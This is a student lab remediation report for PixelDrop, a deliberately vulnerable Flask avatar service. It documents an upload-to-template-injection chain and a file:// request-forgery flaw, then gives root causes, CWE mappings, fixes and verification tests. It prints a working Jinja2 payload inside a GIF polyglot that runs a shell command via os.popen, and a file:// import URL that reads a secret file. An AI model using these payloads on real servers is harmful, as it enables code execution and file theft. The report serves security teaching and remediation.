# PixelDrop — Remediation Report (Web Security Lab 1)

**Team:** Silas HAKUZWIMANA (223001019) & Emelyne UMURERWA (223004393)   **Stack:** Flask / Python 3.12 + Pillow
**Flag (this instance):** `FLAG-223001019-223004393-a7525a131e586ba7`

---

## 1. Summary

PixelDrop is an avatar service with an upload endpoint and a URL-import
endpoint. The vulnerable build contains three real defects that chain into two
independent flag-retrieval paths:

- **V1 — Unrestricted file upload** (CWE-434): the server trusts the
  client-supplied filename and `Content-Type`, never inspects the actual bytes,
  saves into the web root, and enforces no size/dimension limits.
- **V2 — Server-Side Template Injection** (CWE-94 / CWE-1336): `/preview`
  compiles attacker-controlled file bytes as a Jinja2 template, so an uploaded
  polyglot executes server-side.
- **V3 — Server-Side Request Forgery** (CWE-918): `/import` fetches any URL with
  `urllib`, with no scheme allowlist and no IP checks, so `file://` and internal
  addresses are reachable.

Both paths were exploited to read `data/secret.flag`. The fixed build closes all
three and passes a 9-assertion verification matrix (9/9 PASS) while preserving
legitimate avatar upload/import.

---

## 2. Exploit steps + evidence

### Path A — polyglot upload → SSTI (V1 → V2)

1. Upload a file that is a valid-looking GIF but carries a template payload:

   ```
   POST /upload   (multipart; filename="avatar.gif"; Content-Type: image/gif)
   body: GIF89a;{{ cycler.__init__.__globals__.os.popen('cat <flag>').read() }}
   ```

   The `GIF89a` magic + `image/gif` header satisfy the app's checks; the file is
   stored verbatim in `static/uploads/avatar.gif`.
2. Trigger rendering:

   ```
   GET /preview?file=avatar.gif
   ```

   The app reads the bytes and calls `render_template_string(...)` on them, so
   the `{{ ... }}` runs and the flag is returned in the HTML.

### Path B — file:// SSRF (V3)

```
GET /import?url=file:///.../secret.flag
```

`urllib.request.urlopen` opens the `file://` URL; the app echoes the contents.

### Evidence (from `evidence/exploit_output.txt`)

```
[*] PATH A: polyglot upload + SSTI preview
    -> uploading avatar.gif (112 bytes) to /upload
    -> GET http://127.0.0.1:5001/preview?file=avatar.gif
[+] PATH A flag: FLAG-223001019-223004393-a7525a131e586ba7
[*] PATH B: file:// SSRF via /import
    -> GET http://127.0.0.1:5001/import?url=file%3A%2F%2F...secret.flag
[+] PATH B flag: FLAG-223001019-223004393-a7525a131e586ba7

[+] FLAG RETRIEVED: FLAG-223001019-223004393-a7525a131e586ba7
```

Server log snippet (`evidence/server_vuln.log`):

```
"POST /upload HTTP/1.1" 200 -
"GET /preview?file=avatar.gif HTTP/1.1" 200 -
"GET /import?url=file%3A%2F%2F...secret.flag HTTP/1.1" 200 -
```

Reproduce with: `./verify_exploit.sh` (exit 0, flag printed).

---

## 3. Root cause

| Defect | Root cause                                                                                                                                                                                |
| ------ | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| V1     | Trusting attacker-controlled metadata (filename, `Content-Type`) as if it were a security property, and persisting untrusted bytes inside a directory the server will later read/serve. |
| V2     | Mixing untrusted data into the *code* channel: user bytes are concatenated into a template string that is then compiled and executed (data treated as template).                        |
| V3     | No egress policy: the URL is passed to a fetch library that honours dangerous schemes (`file://`) and private addresses, and the response is reflected to the client.                   |

The common theme is **absent input/trust-boundary validation**: metadata trusted
over content (V1), data interpreted as code (V2), and unconstrained outbound
requests (V3).

---

## 4. STRIDE

| Threat                           | Applies | In PixelDrop                                           |
| -------------------------------- | ------- | ------------------------------------------------------ |
| **S**poofing               | —      | (auth out of scope for the lab)                        |
| **T**ampering              | ✓      | Upload arbitrary bytes into the web root (V1).         |
| **R**epudiation            | ~       | No request/audit logging of imports or renders.        |
| **I**nformation disclosure | ✓✓    | Flag read via SSTI (V2) and `file://` SSRF (V3).     |
| **D**enial of service      | ✓      | No size/dimension caps → memory/disk exhaustion (V1). |
| **E**levation of privilege | ✓      | SSTI (V2) yields server-side code execution.           |

---

## 5. CWE mapping

| Defect                 | CWE                                                                                                                                                                |
| ---------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| V1 unrestricted upload | CWE-434 (Unrestricted Upload of File with Dangerous Type); CWE-646 (reliance on file name/extension); related CWE-434/CWE-22 if the filename is used for traversal |
| V2 template injection  | CWE-94 (Code Injection); CWE-1336 (Server-Side Template Injection)                                                                                                 |
| V3 SSRF                | CWE-918 (Server-Side Request Forgery); CWE-73 (External Control of File Name or Path, via `file://`)                                                             |
| Missing caps           | CWE-400 (Uncontrolled Resource Consumption)                                                                                                                        |
| Missing headers        | CWE-693 (Protection Mechanism Failure)                                                                                                                             |

---

## 6. Attack-chain diagram

```
            ┌───────────────────────── Path A: upload → SSTI ─────────────────────────┐
 attacker   │  POST /upload                 GET /preview?file=avatar.gif              │
    │       │  filename=avatar.gif          reads bytes → render_template_string()    │
    │  ──────▶  Content-Type: image/gif ──▶  {{ os.popen('cat flag') }} EXECUTES ──▶  │─┐
    │       │  body: GIF89a;{{payload}}     (V1 trusts metadata)      (V2 SSTI)       │ │
    │       └──────────────────────────────────────────────────────────────────────┘ │
    │                                                                                  ▼
    │       ┌───────────────────── Path B: file:// SSRF ──────────────────┐     data/secret.flag
    └────────▶ GET /import?url=file:///data/secret.flag ──▶ urllib opens  │──▶  (FLAG-223001019-223004393-…)
            │  (V3: no scheme/IP checks)        file:// and echoes bytes  │
            └──────────────────────────────────────────────────────────┘
```

---

## 7. Fix details and why they work

| # | Vuln  | Fix in `fixed_upload.py`                                                                                                                  | Why it works                                                                                                                  |
| - | ----- | ------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------- |
| 1 | V1    | Validate real bytes with `PIL.Image.verify()`; reject non-images                                                                          | Content, not metadata, decides acceptance — a text/PHP/Jinja payload is not a decodable image.                               |
| 2 | V1    | Disallow SVG; allow only raster formats                                                                                                     | Removes the XML/script-bearing vector format entirely.                                                                        |
| 3 | V1/V2 | Re-encode to a fresh JPEG (`convert('RGB')` → `save('JPEG')`)                                                                          | Only pixels survive; trailing polyglot bytes, EXIF, and embedded markup are discarded, so nothing executable remains on disk. |
| 4 | V1    | Server-generated UUID filename; discard client name                                                                                         | Eliminates path traversal and extension tricks.                                                                               |
| 5 | V1    | Store in `data/uploads/` (outside web root); serve via `/media/<id>` with `nosniff` + `Content-Disposition`                         | Stored files are never directly servable as active content; the browser cannot sniff them into HTML/JS.                       |
| 6 | V1    | 2 MiB body cap (`MAX_CONTENT_LENGTH`) + 2048 px dimension cap                                                                             | Bounds resource use (DoS).                                                                                                    |
| 7 | V2    | `/preview` renders from a trusted template; caption is an escaped **variable**                                                      | User data stays in the data channel; `{{ }}` in uploads is never compiled.                                                  |
| 8 | V3    | Scheme allowlist (`http`/`https`); reject `file://`, `ftp://`, …                                                                   | Kills local-file disclosure via the fetcher.                                                                                  |
| 9 | V3    | DNS-resolve host, reject private/loopback/link-local/reserved IPs; no auto-redirect (re-validate each hop); size cap; require a valid image | Blocks internal/metadata SSRF and redirect-based bypass; output can't be an arbitrary file.                                   |

### Verification matrix (`./verify_fix.sh`) — **9/9 PASS**

| Assertion | Checks                                                         |
| --------- | -------------------------------------------------------------- |
| A1        | polyglot upload rejected, no SSTI, no flag leak                |
| A2        | `file://` SSRF blocked (flag not disclosed)                  |
| A3        | loopback `http` SSRF blocked (HTTP 400)                      |
| A4        | SVG upload rejected (HTTP 400)                                 |
| A5        | non-image rejected despite `image/*` Content-Type (HTTP 400) |
| A6        | legit image accepted, stored under 32-hex UUID id              |
| A7        | stored avatar re-encoded to JPEG (payload/EXIF stripped)       |
| A8        | media response sets `X-Content-Type-Options: nosniff`        |
| A9        | oversized upload rejected (HTTP 413)                           |

---

## 8. Three hardening recommendations

1. **Response headers / storage policy.** Serve all user content from a separate
   cookieless origin (e.g. `usercontent.example`) with `Content-Security-Policy: default-src 'none'`, `X-Content-Type-Options: nosniff`, and
   `Content-Disposition: attachment` for anything non-image. Keep the upload
   directory outside the web root with no execute permission.
2. **Image re-encoding + strict decoding.** Always re-encode uploads through a
   maintained library (Pillow), cap decompressed pixel count to defeat
   decompression bombs, and strip metadata. Treat the *decoded* image as the
   only trusted artefact; discard the original bytes.
3. **Egress control + logging.** Route `/import` through an allowlisted, metrics-
   /log-emitting proxy that enforces scheme and IP policy centrally, blocks
   link-local/metadata ranges, and records every outbound request (URL, final
   resolved IP, size, status) so SSRF attempts are auditable and rate-limited.
